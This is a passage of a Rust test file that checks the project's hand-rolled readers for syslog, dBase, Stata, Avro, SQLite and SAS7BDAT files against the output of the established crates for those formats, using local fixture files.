                let refs: Vec<&str> = non_null.iter().map(|s| s.as_str()).collect();
                naive_current_type(&refs).to_string()
            };
            (name.to_string(), current_type, non_null)
        })
        .collect())
}

/// Cross-verification oracle for the hand-rolled syslog parser
/// (`syslog_support` - see Cargo.toml) against the real `regex` crate,
/// kept as a dev-only dependency for exactly this purpose.
#[cfg(feature = "syslog")]
#[test]
fn syslog_reader_matches_the_regex_crate_output_exactly() {
    for (f, rfc5424) in [
        ("tests/fixtures/sample_rfc3164.log", false),
        ("tests/fixtures/sample_rfc3164_no_pri.log", false),
        ("tests/fixtures/sample_rfc5424.log", true),
        ("tests/fixtures/edge_rfc5424_uniform_timestamps.log", true),
    ] {
        let path = Path::new(f);
        let mine = syslog_support::columns_from_syslog(path, None, rfc5424)
            .unwrap_or_else(|e| panic!("{f}: hand-rolled reader failed: {e:?}"));
        let theirs = columns_from_syslog_via_regex(path, rfc5424)
            .unwrap_or_else(|e| panic!("{f}: regex-based oracle failed: {e:?}"));

        assert_eq!(
            mine.iter().map(|c| c.name.clone()).collect::<Vec<_>>(),
            theirs.iter().map(|c| c.0.clone()).collect::<Vec<_>>(),
            "{f}: column names differ"
        );
        for (m, (name, current_type, values)) in mine.iter().zip(theirs.iter()) {
            assert_eq!(
                &m.current_type, current_type,
                "{f} col '{name}': current_type"
            );
            assert_eq!(&m.raw_values, values, "{f} col '{name}': raw values");
        }
    }
}

/// Test-only: `dbase` is a dev-dependency now (see Cargo.toml and
/// docs/history's Dependency footprint section) - `dbase_support`'s own
/// hand-rolled reader replaced it at runtime, so this function's only
/// remaining job is producing the "expected" side of
/// `dbase_reader_matches_the_dbase_crate_output_exactly`. A near-
/// verbatim copy of what `columns_from_dbase` used to be before that
/// module replaced it.
#[cfg(all(test, feature = "dbase"))]
fn dbase_field_type_label_via_dbase_crate(t: dbase::FieldType) -> &'static str {
    match t {
        dbase::FieldType::Character | dbase::FieldType::Memo => "String",
        dbase::FieldType::Numeric
        | dbase::FieldType::Float
        | dbase::FieldType::Double
        | dbase::FieldType::Currency => "f64",
        dbase::FieldType::Integer => "i64",
        dbase::FieldType::Logical => "bool",
        dbase::FieldType::Date => "Date",
        dbase::FieldType::DateTime => "Timestamp",
    }
}

#[cfg(all(test, feature = "dbase"))]
fn dbase_value_to_string_via_dbase_crate(v: &dbase::FieldValue) -> Option<String> {
    use dbase::FieldValue;
    match v {
        FieldValue::Character(s) => s.clone(),
        FieldValue::Numeric(n) => n.map(|x| x.to_string()),
        FieldValue::Logical(b) => b.map(|x| x.to_string()),
        FieldValue::Date(d) => d.map(|x| x.to_string()),
        FieldValue::Float(f) => f.map(|x| x.to_string()),
        FieldValue::Integer(i) => Some(i.to_string()),
        FieldValue::Currency(c) => Some(c.to_string()),
        FieldValue::DateTime(dt) => Some(format!(
            "{} {:02}:{:02}:{:02}",
            dt.date(),
            dt.time().hours(),
            dt.time().minutes(),
            dt.time().seconds()
        )),
        FieldValue::Double(d) => Some(d.to_string()),
        FieldValue::Memo(s) => Some(s.clone()),
    }
}

#[cfg(all(test, feature = "dbase"))]
fn columns_from_dbase_via_dbase_crate(path: &Path, n_samples: usize) -> Result<Vec<ColumnProfile>> {
    let mut reader = dbase::Reader::from_path(path)?;
    let fields: Vec<(String, &'static str)> = reader
        .fields()
        .iter()
        .map(|f| {
            (
                f.name().to_string(),
                dbase_field_type_label_via_dbase_crate(f.field_type()),
            )
        })
        .collect();

    let records = reader.read()?;
    let total = records.len();

    let mut columns = Vec::new();
    for (name, current_type) in fields {
        let raw_values: Vec<String> = records
            .iter()
            .filter_map(|r| r.get(&name).and_then(dbase_value_to_string_via_dbase_crate))
            .collect();
        columns.push(profile_column(
            ColumnInput {
                name,
                current_type: current_type.to_string(),
                raw_values,
                total,
                skip_heuristics: false,
            },
            n_samples,
        ));
    }
    Ok(columns)
}

/// Cross-verification oracle for the hand-rolled dBase reader
/// (`dbase_support` - see Cargo.toml) against the real `dbase` crate,
/// kept as a dev-only dependency for exactly this purpose.
#[cfg(feature = "dbase")]
#[test]
fn dbase_reader_matches_the_dbase_crate_output_exactly() {
    for f in [
        "tests/fixtures/sample.dbf",
        "tests/fixtures/type_detection.dbf",
    ] {
        let path = Path::new(f);
        let mine = dbase_support::columns_from_dbase(path, None, 100)
            .unwrap_or_else(|e| panic!("{f}: hand-rolled reader failed: {e:?}"));
        let theirs = columns_from_dbase_via_dbase_crate(path, 100)
            .unwrap_or_else(|e| panic!("{f}: dbase-crate-based oracle failed: {e:?}"));

        assert_eq!(
            mine.iter().map(|c| &c.name).collect::<Vec<_>>(),
            theirs.iter().map(|c| &c.name).collect::<Vec<_>>(),
            "{f}: column names differ"
        );
        for (m, t) in mine.iter().zip(theirs.iter()) {
            assert_eq!(
                m.current_type, t.current_type,
                "{f} col '{}': current_type",
                m.name
            );
            assert_eq!(
                m.ideal_type, t.ideal_type,
                "{f} col '{}': ideal_type",
                m.name
            );
            assert_eq!(
                m.sample_values, t.sample_values,
                "{f} col '{}': sample_values",
                m.name
            );
        }
    }
}

/// Test-only: `dta` is a dev-dependency now (see Cargo.toml and
/// docs/history's Dependency footprint section) - `stata_support`'s own
/// hand-rolled reader replaced it at runtime, so this function's only
/// remaining job is producing the "expected" side of
/// `stata_reader_matches_the_dta_crate_output_exactly`. A near-
/// verbatim copy of what `columns_from_stata` used to be before that
/// module replaced it.
#[cfg(all(test, feature = "stata"))]
fn stata_value_to_string_via_dta_crate(v: &dta::stata::dta::value::Value) -> Option<String> {
    use dta::stata::dta::value::Value;
    use dta::stata::stata_byte::StataByte;
    use dta::stata::stata_double::StataDouble;
    use dta::stata::stata_float::StataFloat;
    use dta::stata::stata_int::StataInt;
    use dta::stata::stata_long::StataLong;
    match v {
        Value::Byte(StataByte::Present(x)) => Some(x.to_string()),
        Value::Byte(StataByte::Missing(_)) => None,
        Value::Int(StataInt::Present(x)) => Some(x.to_string()),
        Value::Int(StataInt::Missing(_)) => None,
        Value::Long(StataLong::Present(x)) => Some(x.to_string()),
        Value::Long(StataLong::Missing(_)) => None,
        Value::Float(StataFloat::Present(x)) => Some(x.to_string()),
        Value::Float(StataFloat::Missing(_)) => None,
        Value::Double(StataDouble::Present(x)) => Some(x.to_string()),
        Value::Double(StataDouble::Missing(_)) => None,
        Value::String(s) => {
            let s = s.trim();
            if s.is_empty() {
                None
            } else {
                Some(s.to_string())
            }
        }
        Value::LongStringRef(_) => Some("<strL: long string not resolved>".to_string()),
    }
}

#[cfg(all(test, feature = "stata"))]
fn stata_type_label_via_dta_crate(t: dta::stata::dta::variable_type::VariableType) -> &'static str {
    use dta::stata::dta::variable_type::VariableType;
    match t {
        VariableType::Byte | VariableType::Int | VariableType::Long => "i64",
        VariableType::Float | VariableType::Double => "f64",
        VariableType::FixedString(_) | VariableType::LongString => "String",
    }
}

#[cfg(all(test, feature = "stata"))]
fn columns_from_stata_via_dta_crate(path: &Path, n_samples: usize) -> Result<Vec<ColumnProfile>> {
    use dta::stata::dta::dta_reader::DtaReader;

    let mut characteristic_reader = DtaReader::new()
        .from_path(path)?
        .read_header()?
        .read_schema()?;
    characteristic_reader.skip_to_end()?;

    let mut record_reader = characteristic_reader.into_record_reader()?;
    let variables: Vec<(String, &'static str)> = record_reader
        .schema()
        .variables()
        .iter()
        .map(|v| {
            (
                v.name().to_string(),
                stata_type_label_via_dta_crate(v.variable_type()),
            )
        })
        .collect();

    let mut raw: Vec<Vec<Option<String>>> = vec![Vec::new(); variables.len()];
    let mut total = 0usize;
    while let Some(record) = record_reader.read_record()? {
        for (col_idx, value) in record.values().iter().enumerate() {
            raw[col_idx].push(stata_value_to_string_via_dta_crate(value));
        }
        total += 1;
    }

    let mut columns = Vec::new();
    for ((name, current_type), values) in variables.into_iter().zip(raw) {
        let non_null: Vec<String> = values.into_iter().flatten().collect();
        columns.push(profile_column(
            ColumnInput {
                name,
                current_type: current_type.to_string(),
                raw_values: non_null,
                total,
                skip_heuristics: false,
            },
            n_samples,
        ));
    }
    Ok(columns)
}

/// Cross-verification oracle for the hand-rolled Stata reader
/// (`stata_support` - see Cargo.toml) against the real `dta` crate,
/// kept as a dev-only dependency for exactly this purpose.
#[cfg(feature = "stata")]
#[test]
fn stata_reader_matches_the_dta_crate_output_exactly() {
    for f in [
        "tests/fixtures/sample.dta",
        "tests/fixtures/type_detection.dta",
    ] {
        let path = Path::new(f);
        let mine = stata_support::columns_from_stata(path, None, 100)
            .unwrap_or_else(|e| panic!("{f}: hand-rolled reader failed: {e:?}"));
        let theirs = columns_from_stata_via_dta_crate(path, 100)
            .unwrap_or_else(|e| panic!("{f}: dta-crate-based oracle failed: {e:?}"));

        assert_eq!(
            mine.iter().map(|c| &c.name).collect::<Vec<_>>(),
            theirs.iter().map(|c| &c.name).collect::<Vec<_>>(),
            "{f}: column names differ"
        );
        for (m, t) in mine.iter().zip(theirs.iter()) {
            assert_eq!(
                m.current_type, t.current_type,
                "{f} col '{}': current_type",
                m.name
            );
            assert_eq!(
                m.ideal_type, t.ideal_type,
                "{f} col '{}': ideal_type",
                m.name
            );
            assert_eq!(
                m.sample_values, t.sample_values,
                "{f} col '{}': sample_values",
                m.name
            );
        }
    }
}

/// A variable's label and its `(value, text)` value labels.
#[cfg(all(test, feature = "stata"))]
type DtaVariableLabels = (String, Vec<(i32, String)>);

/// Test-only: what the `dta` crate says each variable's label and
/// value labels are - the independent side of
/// `stata_labels_match_the_dta_crate_and_pyreadstat`.
#[cfg(all(test, feature = "stata"))]
fn stata_labels_via_dta_crate(path: &Path) -> Result<Vec<DtaVariableLabels>> {
    use dta::stata::dta::dta_reader::DtaReader;
    use dta::stata::dta::value_label_table::ValueLabelTable;

    let mut characteristic_reader = DtaReader::new()
        .from_path(path)?
        .read_header()?
        .read_schema()?;
    characteristic_reader.skip_to_end()?;
    let mut record_reader = characteristic_reader.into_record_reader()?;
    let variables: Vec<(String, String)> = record_reader
        .schema()
        .variables()
        .iter()
        .map(|v| (v.label().to_string(), v.value_label_name().to_string()))
        .collect();
    record_reader.skip_to_end()?;
    let mut strl_reader = record_reader.into_long_string_reader()?;
    strl_reader.skip_to_end()?;
    let mut label_reader = strl_reader.into_value_label_reader()?;
    let mut table = ValueLabelTable::new();
    label_reader.read_remaining_into(&mut table)?;
    Ok(variables
        .into_iter()
        .map(|(label, set)| {
            let entries = table
                .get(&set)
                .map(|s| {
                    s.entries()
                        .iter()
                        .map(|e| (e.value(), e.label().to_string()))
                        .collect()
                })
                .unwrap_or_default();
            (label, entries)
        })
        .collect())
}

/// Variable labels become the column's `description` and value labels
/// a note, verified for every layout (XML 117/118, binary 113/114)
/// against the `dta` crate's own read of the same file - and, for the
/// values themselves, against what pyreadstat wrote into them.
#[cfg(feature = "stata")]
#[test]
fn stata_labels_match_the_dta_crate_and_pyreadstat() {
    for f in [
        "tests/fixtures/edge_stata_labels_118.dta",
        "tests/fixtures/edge_stata_labels_117.dta",
        "tests/fixtures/edge_stata_labels_114.dta",
        "tests/fixtures/edge_stata_labels_113.dta",
        "tests/fixtures/edge_stata_labels_edge_cases.dta",
        "tests/fixtures/sample.dta",
        "tests/fixtures/type_detection.dta",
    ] {
        let path = Path::new(f);
        let mine = stata_support::columns_from_stata(path, None, 3).unwrap();
        let theirs = stata_labels_via_dta_crate(path)
            .unwrap_or_else(|e| panic!("{f}: dta-crate oracle failed: {e:?}"));
        assert_eq!(mine.len(), theirs.len(), "{f}");
        for (m, (label, entries)) in mine.iter().zip(&theirs) {
            assert_eq!(&m.description, label, "{f} col '{}': description", m.name);
            let expected = {
                let mut shown = ColumnProfile::default();
                let pairs: Vec<(String, String)> = entries
                    .iter()
                    .map(|(v, t)| (v.to_string(), t.clone()))
                    .collect();
                apply_variable_labels(&mut shown, "", &pairs);
                shown.notes
            };
            if expected.is_empty() {
                assert!(
                    !m.notes.contains("value labels"),
                    "{f} col '{}': unexpected value labels in {:?}",
                    m.name,
                    m.notes
                );
            } else {
                assert!(
                    m.notes.contains(&expected),
                    "{f} col '{}': {:?} lacks {expected:?}",
                    m.name,
                    m.notes
                );
            }
        }
    }
}

/// Test-only: `apache-avro` (plus `num-bigint`) is a dev-dependency now
/// (see Cargo.toml and docs/history's Dependency footprint section) -
/// `avro_support`'s own hand-rolled reader replaced it at runtime, so
/// these functions' only remaining job is producing the "expected"
/// side of `avro_reader_matches_the_apache_avro_crate_output_exactly`.
/// A near-verbatim copy of what `columns_from_avro`/`avro_value_to_json`
/// used to be before that module replaced them.
#[cfg(all(test, feature = "avro"))]
fn avro_decimal_to_string_via_apache_avro_crate(
    decimal: apache_avro::Decimal,
    scale: usize,
) -> String {
    let unscaled: num_bigint::BigInt = decimal.into();
    let signed = unscaled.to_string();
    let (negative, digits) = match signed.strip_prefix('-') {
        Some(rest) => (true, rest.to_string()),
        None => (false, signed),
    };
    let mut out = if digits.len() <= scale {
        format!("{}{digits}", "0".repeat(scale + 1 - digits.len()))
    } else {
        digits
    };
    if scale > 0 {
        out.insert(out.len() - scale, '.');
    }
    if negative {
        out.insert(0, '-');
    }
    out
}

#[cfg(all(test, feature = "avro"))]
fn avro_value_to_json_via_apache_avro_crate(
    v: &apache_avro::types::Value,
    schema: Option<&apache_avro::Schema>,
) -> JsonValue {
    use apache_avro::Schema;
    use apache_avro::types::Value as AvroValue;
    match v {
        AvroValue::Null => JsonValue::Null,
        AvroValue::Boolean(b) => JsonValue::Bool(*b),
        AvroValue::Int(i) => JsonValue::Number((*i).into()),
        AvroValue::Long(i) => JsonValue::Number((*i).into()),
        AvroValue::Float(f) => {
            json_support::Number::from_f64(f64::from(*f)).map_or(JsonValue::Null, JsonValue::Number)
        }
        AvroValue::Double(f) => {
            json_support::Number::from_f64(*f).map_or(JsonValue::Null, JsonValue::Number)
        }
        AvroValue::String(s) | AvroValue::Enum(_, s) => JsonValue::String(s.clone()),
        AvroValue::Bytes(b) | AvroValue::Fixed(_, b) => {
            JsonValue::String(b.iter().map(|byte| format!("{byte:02x}")).collect())
        }
        AvroValue::Union(idx, inner) => {
            let variant_schema = match schema {
                Some(Schema::Union(u)) => u.get_variant(*idx as usize).ok(),
                _ => None,
            };
            avro_value_to_json_via_apache_avro_crate(inner, variant_schema)
        }
        AvroValue::Array(items) => {
            let item_schema = match schema {
                Some(Schema::Array(a)) => Some(a.items.as_ref()),
                _ => None,
            };
            JsonValue::Array(
                items
                    .iter()
                    .map(|i| avro_value_to_json_via_apache_avro_crate(i, item_schema))
                    .collect(),
            )
        }
        AvroValue::Map(m) => {
            let value_schema = match schema {
                Some(Schema::Map(ms)) => Some(ms.types.as_ref()),
                _ => None,
            };
            JsonValue::Object(
                m.iter()
                    .map(|(k, v)| {
                        (
                            k.clone(),
                            avro_value_to_json_via_apache_avro_crate(v, value_schema),
                        )
                    })
                    .collect(),
            )
        }
        AvroValue::Record(fields) => {
            let record_schema = match schema {
                Some(Schema::Record(rs)) => Some(rs),
                _ => None,
            };
            JsonValue::Object(
                fields
                    .iter()
                    .map(|(k, v)| {
                        let field_schema = record_schema.and_then(|rs| {
                            rs.lookup
                                .get(k)
                                .and_then(|&i| rs.fields.get(i))
                                .map(|f| &f.schema)
                        });
                        (
                            k.clone(),
                            avro_value_to_json_via_apache_avro_crate(v, field_schema),
                        )
                    })
                    .collect(),
            )
        }
        AvroValue::Date(days) => EpochDate::from_days(i64::from(*days))
            .map_or(JsonValue::Null, |d| JsonValue::String(d.format_ymd())),
        AvroValue::Uuid(u) => JsonValue::String(u.to_string()),
        AvroValue::TimestampMillis(ms) | AvroValue::LocalTimestampMillis(ms) => {
            EpochDateTime::from_unix_millis(*ms)
                .map_or(JsonValue::Null, |dt| JsonValue::String(dt.format_t_frac(3)))
        }
        AvroValue::TimestampMicros(us) | AvroValue::LocalTimestampMicros(us) => {
            EpochDateTime::from_unix_micros(*us)
                .map_or(JsonValue::Null, |dt| JsonValue::String(dt.format_t_frac(6)))
        }
        AvroValue::TimestampNanos(ns) | AvroValue::LocalTimestampNanos(ns) => {
            let secs = ns.div_euclid(1_000_000_000);
            let subsec_nanos = ns.rem_euclid(1_000_000_000) as u32;
            EpochDateTime::from_unix_seconds(secs, subsec_nanos)
                .map_or(JsonValue::Null, |dt| JsonValue::String(dt.format_t_frac(9)))
        }
        AvroValue::TimeMillis(ms) => {
            let secs = (ms.div_euclid(1000)).rem_euclid(86_400) as u32;
            let nanos = ms.rem_euclid(1000) as u32 * 1_000_000;
            EpochTime::from_seconds_since_midnight(secs, nanos)
                .map_or(JsonValue::Null, |t| JsonValue::String(t.format_hms_frac(3)))
        }
        AvroValue::TimeMicros(us) => {
            let secs = (us.div_euclid(1_000_000)).rem_euclid(86_400) as u32;
            let nanos = us.rem_euclid(1_000_000) as u32 * 1000;
            EpochTime::from_seconds_since_midnight(secs, nanos)
                .map_or(JsonValue::Null, |t| JsonValue::String(t.format_hms_frac(6)))
        }
        AvroValue::Decimal(d) => match schema {
            Some(Schema::Decimal(ds)) => JsonValue::String(
                avro_decimal_to_string_via_apache_avro_crate(d.clone(), ds.scale),
            ),
            _ => JsonValue::String(format!("{d:?}")),
        },
        AvroValue::BigDecimal(bg) => JsonValue::String(bg.to_string()),
        other => JsonValue::String(format!("{other:?}")),
    }
}

#[cfg(all(test, feature = "avro"))]
fn columns_from_avro_via_apache_avro_crate(
    path: &Path,
    n_samples: usize,
) -> Result<Vec<ColumnProfile>> {
    use apache_avro::Reader as AvroReader;

    let file = std::fs::File::open(path)?;
    let reader = AvroReader::new(file)?;
    let schema = reader.writer_schema().clone();

    let mut values: Vec<JsonValue> = Vec::new();
    for value_result in reader {
        let value = value_result?;
        values.push(avro_value_to_json_via_apache_avro_crate(
            &value,
            Some(&schema),
        ));
    }

    if values.iter().all(JsonValue::is_object) {
        let records: Vec<json_support::Map> = values
            .into_iter()
            .map(|v| match v {
                JsonValue::Object(m) => m,
                _ => unreachable!("just checked every value is an object"),
            })
            .collect();
        Ok(profile_json_records(&records, n_samples))
    } else {
        let total = values.len();
        let refs: Vec<&JsonValue> = values.iter().filter(|v| !v.is_null()).collect();
        Ok(profile_json_path(
            "value".to_string(),
            total,
            refs,
            n_samples,
        ))
    }
}

/// Cross-verification oracle for the hand-rolled Avro reader
/// (`avro_support` - see Cargo.toml) against the real `apache-avro`
/// crate, kept as a dev-only dependency for exactly this purpose.
#[cfg(feature = "avro")]
#[test]
fn avro_reader_matches_the_apache_avro_crate_output_exactly() {
    for f in [
        "tests/fixtures/sample.avro",
        "tests/fixtures/type_detection.avro",
        "tests/fixtures/avro_logical_types.avro",
        "tests/fixtures/edge_avro_scalar_records.avro",
        "tests/fixtures/edge_avro_snappy_codec.avro",
        "tests/fixtures/edge_avro_named_type_refs.avro",
    ] {
        let path = Path::new(f);
        let mine = avro_support::columns_from_avro(path, None, 100)
            .unwrap_or_else(|e| panic!("{f}: hand-rolled reader failed: {e:?}"));
        let theirs = columns_from_avro_via_apache_avro_crate(path, 100)
            .unwrap_or_else(|e| panic!("{f}: apache-avro-based oracle failed: {e:?}"));

        assert_eq!(
            mine.iter().map(|c| &c.name).collect::<Vec<_>>(),
            theirs.iter().map(|c| &c.name).collect::<Vec<_>>(),
            "{f}: column names differ"
        );
        for (m, t) in mine.iter().zip(theirs.iter()) {
            assert_eq!(
                m.current_type, t.current_type,
                "{f} col '{}': current_type",
                m.name
            );
            assert_eq!(
                m.ideal_type, t.ideal_type,
                "{f} col '{}': ideal_type",
                m.name
            );
            assert_eq!(
                m.sample_values, t.sample_values,
                "{f} col '{}': sample_values",
                m.name
            );
        }
    }
}

/// Cross-verification oracle for the hand-rolled SQLite reader
/// (`sqlite_support` - see Cargo.toml) - a near-verbatim copy of this
/// project's own former `rusqlite`-based `columns_from_sqlite`, kept
/// as a dev-only dependency for exactly this purpose. Unlike every
/// other oracle in this file, `rusqlite` was never itself a Rust
/// reimplementation of the on-disk format - it's an FFI binding over
/// the real, linked SQLite C library - so this comparison is against
/// a genuinely independent codebase, not just a different Rust parser
/// of the same spec.
#[cfg(all(test, feature = "sqlite"))]
fn columns_from_sqlite_via_rusqlite(
    path: &Path,
    nrows: Option<usize>,
    n_samples: usize,
) -> Result<Vec<(String, Vec<ColumnProfile>)>> {
    use rusqlite::Connection;
    use rusqlite::types::ValueRef;

    let conn = Connection::open(path).with_context(|| format!("failed to open {path:?}"))?;
    let mut table_stmt = conn
            .prepare("SELECT name FROM sqlite_master WHERE type='table' AND name NOT LIKE 'sqlite_%' ORDER BY name")
            .with_context(|| format!("failed to list tables in {path:?}"))?;
    let table_names: Vec<String> = table_stmt
        .query_map([], |row| row.get::<_, String>(0))
        .and_then(Iterator::collect)
        .with_context(|| format!("failed to list tables in {path:?}"))?;
    drop(table_stmt);

    if table_names.is_empty() {
        bail!("no user tables found in {path:?}");
    }

    let mut out = Vec::new();
    for table in table_names {
        let query = match nrows {
            Some(n) => format!("SELECT * FROM \"{table}\" LIMIT {n}"),
            None => format!("SELECT * FROM \"{table}\""),
        };
        let mut stmt = conn
            .prepare(&query)
            .with_context(|| format!("failed to query table '{table}' in {path:?}"))?;
        let col_names: Vec<String> = stmt.column_names().iter().map(|s| s.to_string()).collect();
        let n_cols = col_names.len();

        let mut raw: Vec<Vec<Option<String>>> = vec![Vec::new(); n_cols];
        let mut kind_counts: Vec<SqlKindCounts> = vec![SqlKindCounts::default(); n_cols];

        let mut rows = stmt
            .query([])
            .with_context(|| format!("failed to query table '{table}' in {path:?}"))?;
        while let Some(row) = rows
            .next()
            .with_context(|| format!("failed reading a row from '{table}' in {path:?}"))?
        {
            for i in 0..n_cols {
                let value_ref = row.get_ref(i).with_context(|| {
                    format!("failed reading a value from '{table}' in {path:?}")
                })?;
                let value = match value_ref {
                    ValueRef::Null => None,
                    ValueRef::Integer(v) => {
                        kind_counts[i].increment(SqlKind::Integer);
                        Some(v.to_string())
                    }
                    ValueRef::Real(v) => {
                        kind_counts[i].increment(SqlKind::Real);
                        Some(v.to_string())
                    }
                    ValueRef::Text(t) => {
                        kind_counts[i].increment(SqlKind::Text);
                        Some(String::from_utf8_lossy(t).into_owned())
                    }
                    ValueRef::Blob(b) => {
                        kind_counts[i].increment(SqlKind::Blob);
                        Some(format!("<blob: {} bytes>", b.len()))
                    }
                };
                raw[i].push(value);
            }
        }

        let mut profiles = Vec::new();
        for (i, name) in col_names.into_iter().enumerate() {
            let non_null: Vec<String> = raw[i].iter().filter_map(|v| v.clone()).collect();
            let current_type = if kind_counts[i].is_empty() {
                "null".to_string()
            } else {
                describe_sql_kinds(&kind_counts[i])
            };
            let col = ColumnInput {
                name,
                current_type,
                raw_values: non_null,
                total: raw[i].len(),
                skip_heuristics: false,
            };
            profiles.push(profile_column(col, n_samples));
        }
        out.push((table, profiles));
    }
    Ok(out)
}

#[cfg(feature = "sqlite")]
#[test]
fn sqlite_reader_matches_the_rusqlite_crate_output_exactly() {
    for f in [
        "tests/fixtures/sample.sqlite",
        "tests/fixtures/edge_sqlite_view_excluded.sqlite",
        "tests/fixtures/type_detection.sqlite",
        "tests/fixtures/edge_zero_rows.sqlite",
        "tests/fixtures/edge_sqlite_overflow_pages.sqlite",
        "tests/fixtures/edge_sqlite_table_level_primary_key.sqlite",
    ] {
        let path = Path::new(f);
        let mine = sqlite_support::columns_from_sqlite(path, None, 100)
            .unwrap_or_else(|e| panic!("{f}: hand-rolled reader failed: {e:?}"));
        let theirs = columns_from_sqlite_via_rusqlite(path, None, 100)
            .unwrap_or_else(|e| panic!("{f}: rusqlite-based oracle failed: {e:?}"));

        assert_eq!(
            mine.iter().map(|(t, _)| t).collect::<Vec<_>>(),
            theirs.iter().map(|(t, _)| t).collect::<Vec<_>>(),
            "{f}: table names differ"
        );
        for ((mt, mcols), (_, tcols)) in mine.iter().zip(theirs.iter()) {
            assert_eq!(
                mcols.iter().map(|c| &c.name).collect::<Vec<_>>(),
                tcols.iter().map(|c| &c.name).collect::<Vec<_>>(),
                "{f} table '{mt}': column names differ"
            );
            for (m, t) in mcols.iter().zip(tcols.iter()) {
                assert_eq!(
                    m.current_type, t.current_type,
                    "{f} table '{mt}' col '{}': current_type",
                    m.name
                );
                assert_eq!(
                    m.ideal_type, t.ideal_type,
                    "{f} table '{mt}' col '{}': ideal_type",
                    m.name
                );
                assert_eq!(
                    m.sample_values, t.sample_values,
                    "{f} table '{mt}' col '{}': sample_values",
                    m.name
                );
            }
        }
    }
}

/// Cross-verification oracle for the hand-rolled SAS7BDAT reader
/// (`sas7bdat_support` - see Cargo.toml), a near-verbatim copy of
/// this project's own former `sas7bdat`-crate-based reader.
#[cfg(all(test, feature = "sas7bdat"))]
fn sas_logical_type_label_via_sas7bdat_crate(t: sas7bdat::LogicalType) -> &'static str {
    use sas7bdat::LogicalType;
    match t {
        LogicalType::Integer => "i64",
        LogicalType::Float => "f64",
        LogicalType::String | LogicalType::Bytes => "String",
        LogicalType::Date => "Date",
        LogicalType::DateTime => "Timestamp",
        LogicalType::Time => "Time",
    }
}

#[cfg(all(test, feature = "sas7bdat"))]
fn sas_cell_to_string_via_sas7bdat_crate(v: &sas7bdat::CellValue) -> Option<String> {
    use sas7bdat::CellValue;
    match v {
        CellValue::Null => None,
        CellValue::Int32(x) => Some(x.to_string()),
        CellValue::Int64(x) => Some(x.to_string()),
        CellValue::Float64(x) => Some(x.to_string()),
        CellValue::Str(s) => {
            let s = s.trim();
            if s.is_empty() {
                None
            } else {
                Some(s.to_string())
            }
        }
        CellValue::Bytes(b) => Some(b.iter().map(|byte| format!("{byte:02x}")).collect()),
        CellValue::Date(d) => {
            EpochDate::from_days(i64::from(d.unix_days())).map(|date| date.format_ymd())
        }
        CellValue::DateTime(dt) => {
            EpochDateTime::from_unix_seconds(dt.unix_seconds(), 0).map(|dt| dt.format_space())
        }
        CellValue::Time(t) => EpochTime::from_seconds_since_midnight(
            u32::try_from(t.seconds_since_midnight).unwrap_or(0),
            0,
        )
        .map(|nt| nt.format_hms()),
    }
}

#[cfg(all(test, feature = "sas7bdat"))]
fn columns_from_sas7bdat_via_sas7bdat_crate(
    path: &Path,
    nrows: Option<usize>,
    n_samples: usize,
) -> Result<Vec<ColumnProfile>> {
    use std::ops::ControlFlow;

    let ds = sas7bdat::Dataset::open(path)
        .map_err(|e| anyhow!("{e}"))
        .with_context(|| format!("failed to open {path:?}"))?;

    let names: Vec<String> = ds.columns().iter().map(|c| c.name.clone()).collect();
    let current_types: Vec<&'static str> = ds
        .columns()
        .iter()
        .map(|c| sas_logical_type_label_via_sas7bdat_crate(c.logical_type))
        .collect();

    let mut raw: Vec<Vec<Option<String>>> = vec![Vec::new(); names.len()];
    let mut total = 0usize;
    ds.scan()
        .visit_rows(|row| {
            for (col_idx, value) in row.iter().enumerate() {
                raw[col_idx].push(sas_cell_to_string_via_sas7bdat_crate(value));
            }
            total += 1;
            if nrows.is_some_and(|limit| total >= limit) {
                Ok(ControlFlow::Break(()))
            } else {
                Ok(ControlFlow::Continue(()))
            }
        })
        .map_err(|e| anyhow!("{e}"))
        .with_context(|| format!("failed reading records from {path:?}"))?;

    let mut columns = Vec::new();
    for ((name, current_type), values) in names.into_iter().zip(current_types).zip(raw) {
        let non_null: Vec<String> = values.into_iter().flatten().collect();
        columns.push(profile_column(
            ColumnInput {
                name,
                current_type: current_type.to_string(),
                raw_values: non_null,
                total,
                skip_heuristics: false,
            },
            n_samples,
        ));
    }
    Ok(columns)
}

#[cfg(feature = "sas7bdat")]
#[test]
fn sas7bdat_reader_matches_the_sas7bdat_crate_output_exactly() {
    for f in [
        "tests/fixtures/sas7bdat_people_nonascii.sas7bdat",
        "tests/fixtures/sas7bdat_pandas_windows1251.sas7bdat",
        "tests/fixtures/sas7bdat_pandas_airline.sas7bdat",
        "tests/fixtures/sas7bdat_pandas_cars.sas7bdat",
    ] {
        let path = Path::new(f);
        let mine = sas7bdat_support::columns_from_sas7bdat(path, None, 100)
            .unwrap_or_else(|e| panic!("{f}: hand-rolled reader failed: {e:?}"));
        let theirs = columns_from_sas7bdat_via_sas7bdat_crate(path, None, 100)
            .unwrap_or_else(|e| panic!("{f}: sas7bdat-crate-based oracle failed: {e:?}"));

        assert_eq!(
            mine.iter().map(|c| &c.name).collect::<Vec<_>>(),
            theirs.iter().map(|c| &c.name).collect::<Vec<_>>(),
            "{f}: column names differ"
        );
        for (m, t) in mine.iter().zip(theirs.iter()) {
            assert_eq!(
                m.current_type, t.current_type,
                "{f} col '{}': current_type",
                m.name
            );
            assert_eq!(
                m.sample_values, t.sample_values,
                "{f} col '{}': sample_values",
                m.name
            );
            assert_eq!(
                m.missing_pct, t.missing_pct,
                "{f} col '{}': missing_pct",
                m.name
            );
        }
    }
}

/// A column's `LABEL` becomes its `description`, checked against the
/// `sas7bdat` crate's own `ColumnMeta::label` on every fixture (the
/// two pandas files carry real ones; the rest have none, which must
/// stay an empty description).
#[cfg(feature = "sas7bdat")]
#[test]
fn sas7bdat_labels_match_the_sas7bdat_crate() {
    let mut labelled = 0;
    for f in [
        "tests/fixtures/sas7bdat_people_nonascii.sas7bdat",
        "tests/fixtures/sas7bdat_pandas_windows1251.sas7bdat",
        "tests/fixtures/sas7bdat_pandas_airline.sas7bdat",
        "tests/fixtures/sas7bdat_pandas_cars.sas7bdat",
    ] {
        let path = Path::new(f);
        let mine = sas7bdat_support::columns_from_sas7bdat(path, None, 3).unwrap();
        let ds = sas7bdat::Dataset::open(path).unwrap();
        let theirs: Vec<String> = ds
            .columns()
            .iter()
            .map(|c| c.label.clone().unwrap_or_default())
            .collect();
        assert_eq!(
            mine.iter()
                .map(|c| c.description.clone())
                .collect::<Vec<_>>(),
            theirs,
            "{f}"
        );
        labelled += theirs.iter().filter(|l| !l.is_empty()).count();
    }
    assert!(
        labelled >= 8,
        "the labelled fixtures must actually have labels"
